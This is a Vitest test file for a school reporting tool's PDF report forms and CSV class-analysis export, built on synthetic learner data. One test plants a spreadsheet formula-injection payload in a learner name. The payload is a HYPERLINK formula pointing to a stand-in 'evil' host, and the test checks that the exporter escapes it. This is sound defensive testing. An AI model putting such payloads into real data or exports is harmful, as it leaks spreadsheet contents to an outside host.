import { mkdirSync, writeFileSync } from "node:fs";
import { beforeEach, describe, expect, it, vi } from "vitest";
import type { ClassAnalysis, ClassAnalysisResponse, ReportForm, ReportFormsResponse, ScaleRow, StudentResult } from "./types";

const saved: { name: string; blob: Blob }[] = [];
vi.mock("./download", () => ({
  downloadBlob: (name: string, blob: Blob) => saved.push({ name, blob }),
  safeFilename: (s: string) => s.replace(/[^A-Za-z0-9 ._-]/g, "").trim(),
}));

const { downloadReportForms, downloadClassAnalysis, classAnalysisCsv, achievementKey, longDate, ordinal } = await import("./pdfForms");

const SCALE: ScaleRow[] = [
  { grade: "EE1", minPercent: 90, maxPercent: 100, points: 8, descriptor: "Exceptional" },
  { grade: "EE2", minPercent: 75, maxPercent: 89, points: 7, descriptor: "Very Good" },
  { grade: "ME1", minPercent: 58, maxPercent: 74, points: 6, descriptor: "Good" },
  { grade: "ME2", minPercent: 41, maxPercent: 57, points: 5, descriptor: "Fair" },
  { grade: "AE1", minPercent: 31, maxPercent: 40, points: 4, descriptor: "Needs Improvement" },
  { grade: "AE2", minPercent: 21, maxPercent: 30, points: 3, descriptor: "Below Average" },
  { grade: "BE1", minPercent: 11, maxPercent: 20, points: 2, descriptor: "Well Below Average" },
  { grade: "BE2", minPercent: 0, maxPercent: 10, points: 1, descriptor: "Minimal" },
];
const level = (p: number) => SCALE.find((b) => p >= b.minPercent)!.grade;

const AREAS = ["Mathematics", "English", "Kiswahili", "Social Studies", "Integrated Science", "Religious Education", "Pre-Technical Studies", "Creative Arts and Sports", "Agriculture and Nutrition"];
const school = { name: "Sample Junior School", address: "P.O. Box 100-00100, Sample Town", motto: "Learning for life", email: "office@sample.example", phone: null, principalName: "A. Principal", county: "Sample" };

function form(n: number): ReportForm {
  const rows = AREAS.map((a, i) => {
    const end = (n * 7 + i * 11) % 100;
    const mid = (n * 5 + i * 13) % 100;
    return {
      learningArea: a,
      code: `C${i}`,
      mid: { percent: mid, level: level(mid), status: "PRESENT" as const },
      end: i === 4 && n === 1 ? { percent: null, level: null, status: "ABSENT" as const } : { percent: end, level: level(end), status: "PRESENT" as const },
      remark: "Good performance.",
    };
  });
  return {
    studentId: `s${n}`,
    name: `Learner Sample${n}`,
    admissionNumber: `A${n}`,
    upi: n === 2 ? "UPI12345" : null,
    gender: n % 2 ? "F" : "M",
    grade: "Grade 7",
    stream: "A",
    rows,
    totals: { total: 604, average: 67.1, overallLevel: "ME1", points: 6, position: n === 3 ? 4 : null },
    attendance: n === 2 ? { daysOpen: 62, daysPresent: 58 } : null,
    facilitatorRemark: "Learner has met expectations this term, showing good understanding across most learning areas. Creative Arts and Sports is a particular strength. Extra support in Mathematics is strongly recommended.",
    remarkIsSuggested: true,
    headTeacherRemark: n === 2 ? "Keep up the good work." : null,
  };
}

function formsData(count: number, withMid = true): ReportFormsResponse {
  return {
    school,
    term: { name: "Term 3", word: "Three", year: "2026" },
    closing: "2026-10-23T00:00:00.000Z",
    opening: "2027-01-04T00:00:00.000Z",
    scale: SCALE,
    examNames: { mid: withMid ? "Mid-term" : null, end: "End-term" },
    outOf: 55,
    forms: Array.from({ length: count }, (_, i) => form(i + 1)),
  };
}

function result(n: number, gender: string, ranked: boolean): StudentResult {
  const subjects = AREAS.map((a, i) => {
    const p = (n * 3 + i * 9) % 100;
    return { subject: a, code: `C${i}`, status: "PRESENT" as const, score: p, maxMarks: 100, percent: p, grade: level(p), points: 1, descriptor: null, rank: 1 };
  });
  const mean = subjects.reduce((s, c) => s + (c.percent ?? 0), 0) / subjects.length;
  return { studentId: `s${n}`, admissionNumber: `A${n}`, name: `Learner Sample${n}`, gender, stream: "Grade 7 A", subjects, meanPercent: Math.round(mean * 10) / 10, meanGrade: level(mean), meanDescriptor: null, totalPoints: 0, rank: ranked ? n : null };
}

function analysisData(count: number, ranked = true): ClassAnalysisResponse {
  const results = Array.from({ length: count }, (_, i) => result(i + 1, i % 2 ? "M" : "F", ranked));
  const analysis: ClassAnalysis = {
    learners: count,
    classMean: 45.2,
    classLevel: "ME2",
    subjectRanking: AREAS.map((a, i) => ({ position: i + 1, subject: a, code: `C${i}`, mean: 60 - i * 5, level: level(60 - i * 5), counted: count })),
    genderOverall: [
      { group: "Female", learners: Math.ceil(count / 2), mean: 47.1, difference: 1.9, level: "ME2" },
      { group: "Male", learners: Math.floor(count / 2), mean: 43.0, difference: -2.2, level: "ME2" },
      { group: "Class (overall)", learners: count, mean: 45.2, difference: 0, level: "ME2" },
    ],
    genderBySubject: AREAS.map((a, i) => ({ subject: a, code: `C${i}`, female: 62 - i * 5, male: 58 - i * 5, class: 60 - i * 5, femaleDifference: 2, maleDifference: -2 })),
    levelOrder: SCALE.map((b) => b.grade),
    distribution: ["Female", "Male", "Class"].map((g) => ({
      group: g,
      counts: Object.fromEntries(SCALE.map((b, i) => [b.grade, i + 1])),
      percents: Object.fromEntries(SCALE.map((b, i) => [b.grade, (i + 1) / 36])),
      total: 36,
    })),
    withoutResult: 0,
  };
  return {
    school,
    exam: { id: "e", name: "End-term", status: "PUBLISHED", term: "Term 3", year: "2026", curriculum: "CBC_CBE", rankingPolicy: ranked ? "COMPETITION" : "NONE", scaleName: "CBE 8-level", scale: SCALE },
    subjects: AREAS.map((a, i) => ({ examSubjectId: `x${i}`, subject: a, code: `C${i}`, maxMarks: 100 })),
    results,
    analysis,
  };
}

const text = async (b: Blob) => new TextDecoder("latin1").decode(new Uint8Array(await b.arrayBuffer()));
beforeEach(() => (saved.length = 0));

describe("helpers", () => {
  it("writes dates the way a school prints them", () => {
    expect(longDate("2027-01-04T00:00:00.000Z")).toBe("4th January 2027");
    expect(longDate("2026-10-23T00:00:00.000Z")).toBe("23rd October 2026");
    expect(longDate("2026-03-02T00:00:00.000Z")).toBe("2nd March 2026");
    expect(longDate(null)).toBe("");
    expect(ordinal(11)).toBe("11th");
    expect(ordinal(12)).toBe("12th");
    expect(ordinal(13)).toBe("13th");
    expect(ordinal(21)).toBe("21st");
  });
  it("builds the achievement key from the scale", () => {
    expect(achievementKey(SCALE)).toEqual([
      "EE1/EE2 Exceeding Expectation",
      "ME1/ME2 Meeting Expectation",
      "AE1/AE2 Approaching Expectation",
      "BE1/BE2 Below Expectation",
    ]);
    expect(achievementKey([{ grade: "EE", minPercent: 75, maxPercent: 100, points: 4, descriptor: null }, { grade: "BE", minPercent: 0, maxPercent: 74, points: 1, descriptor: null }])).toEqual(["EE Exceeding Expectation", "BE Below Expectation"]);
    expect(achievementKey([{ grade: "A", minPercent: 80, maxPercent: 100, points: 12, descriptor: null }])).toEqual([]);
  });
});

describe("report forms", () => {
  it("makes one page per learner and names the file after the class", async () => {
    const d = formsData(3);
    downloadReportForms(d, d.forms, "Grade 7 A");
    expect(saved).toHaveLength(1);
    expect(saved[0].name).toBe("Grade 7 A report forms Term 3 2026.pdf");
    const t = await text(saved[0].blob);
    expect(t.match(/\/Type \/Page\b/g)).toHaveLength(3);
    expect(t).not.toMatch(/jsPDF/);
  });
  it("names a single learner's file after them", () => {
    const d = formsData(1);
    downloadReportForms(d, d.forms, "x");
    expect(saved[0].name).toBe("Learner Sample1 report form.pdf");
  });
  it("still prints when there is no mid-term exam", () => {
    const d = formsData(2, false);
    expect(() => downloadReportForms(d, d.forms, "x")).not.toThrow();
  });
  it("keeps every form on a single page, even with twelve learning areas", async () => {
    const d = formsData(1);
    const extra = Array.from({ length: 3 }, (_, i) => ({ ...d.forms[0].rows[0], learningArea: `Extra area ${i}`, code: `E${i}` }));
    d.forms[0].rows.push(...extra);
    downloadReportForms(d, d.forms, "x");
    expect((await text(saved[0].blob)).match(/\/Type \/Page\b/g)).toHaveLength(1);
  });
  it("writes sample forms for a visual check when asked", () => {
    const out = process.env.EDUTRACK_PDF_OUT;
    if (!out) return;
    mkdirSync(out, { recursive: true });
    const d = formsData(3);
    downloadReportForms(d, d.forms, "Sample");
    return saved[0].blob.arrayBuffer().then((b) => writeFileSync(`${out}/report-forms.pdf`, Buffer.from(b)));
  });
});

describe("class analysis", () => {
  it("makes the five sections, with a rank column only when the scale ranks", async () => {
    downloadClassAnalysis(analysisData(40), "Grade 7");
    const t = await text(saved[0].blob);
    expect(t.match(/\/Type \/Page\b/g)!.length).toBeGreaterThanOrEqual(5);
    expect(saved[0].name).toBe("Grade 7 analysis End-term.pdf");
    expect(t).not.toMatch(/jsPDF/);
    expect(() => downloadClassAnalysis(analysisData(5, false), "Grade 7")).not.toThrow();
  });
  it("exports every section to CSV", () => {
    const csv = classAnalysisCsv(analysisData(4));
    for (const heading of ["Learner results", "Subject analysis", "Gender analysis", "Gender by subject", "Performance level distribution"]) {
      expect(csv).toContain(heading);
    }
    expect(csv.split("\r\n").length).toBeGreaterThan(30);
  });
  it("quotes names that contain commas", () => {
    const d = analysisData(2);
    d.results[0].name = "Surname, First";
    expect(classAnalysisCsv(d)).toContain('"Surname, First"');
  });
  it("does not let a learner name run as a spreadsheet formula", () => {
    const d = analysisData(2);
    d.results[0].name = '=HYPERLINK("http://evil/?"&A2,"Click")';
    const csv = classAnalysisCsv(d);
    expect(csv).not.toMatch(/(^|,)"?=HYPERLINK/m);
    expect(csv).toContain("'=HYPERLINK");
  });
  it("writes a sample analysis for a visual check when asked", () => {
    const out = process.env.EDUTRACK_PDF_OUT;
    if (!out) return;
    mkdirSync(out, { recursive: true });
    downloadClassAnalysis(analysisData(40), "Grade 7");
    return saved[0].blob.arrayBuffer().then((b) => writeFileSync(`${out}/class-analysis.pdf`, Buffer.from(b)));
  });
});
